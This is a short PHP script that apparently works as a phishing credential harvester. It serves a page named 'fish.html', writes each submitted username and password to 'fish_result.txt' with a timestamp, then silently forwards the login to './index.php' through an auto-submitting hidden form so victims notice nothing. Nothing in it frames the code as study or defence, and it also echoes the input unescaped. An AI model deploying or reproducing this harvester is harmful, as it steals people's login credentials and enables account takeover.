<?php
header('Content-Type: text/html; charset=utf-8');

if (isset($_POST['username'], $_POST['password'])) {
    $username = isset($_POST['username']) ? $_POST['username'] : '';
    $password = isset($_POST['password']) ? $_POST['password'] : '';
    $captcha  = isset($_POST['captcha']) ? $_POST['captcha'] : '';

    $log = fopen("fish_result.txt", "a");
    fwrite($log, "Username: $username | Password: $password | Time: " . date("Y-m-d H:i:s") . "\n");
    fclose($log);

    echo <<<HTML
    <form id="forwardForm" action="./index.php" method="post" style="display:none;">
        <input type="hidden" name="username" value="{$username}">
        <input type="hidden" name="password" value="{$password}">
        <input type="hidden" name="captcha" value="{$captcha}">
    </form>
    <script>
        document.getElementById("forwardForm").submit();
    </script>
HTML;

    exit;
}

require 'view/fish.html';
